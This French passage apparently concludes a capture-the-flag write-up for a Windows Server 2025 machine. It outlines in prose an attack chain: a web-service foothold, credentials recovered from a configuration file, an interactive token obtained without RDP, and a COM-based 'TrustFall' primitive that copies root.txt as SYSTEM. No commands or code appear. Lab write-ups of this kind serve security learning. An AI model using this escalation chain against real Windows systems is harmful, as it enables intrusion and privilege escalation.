> Nous avons obtenu un accès `DARKTRUST\svc_web`, récupéré les identifiants de `sarah`, obtenu un token `INTERACTIVE` sans RDP, puis utilisé TrustFall pour faire copier `root.txt` par `TiWorker.exe` en `SYSTEM`. La machine illustre une chaîne typique Windows Server 2025 : un service web ancien, des credentials réversibles dans une configuration, et une primitive COM locale qui transforme un simple utilisateur interactif en `SYSTEM`.
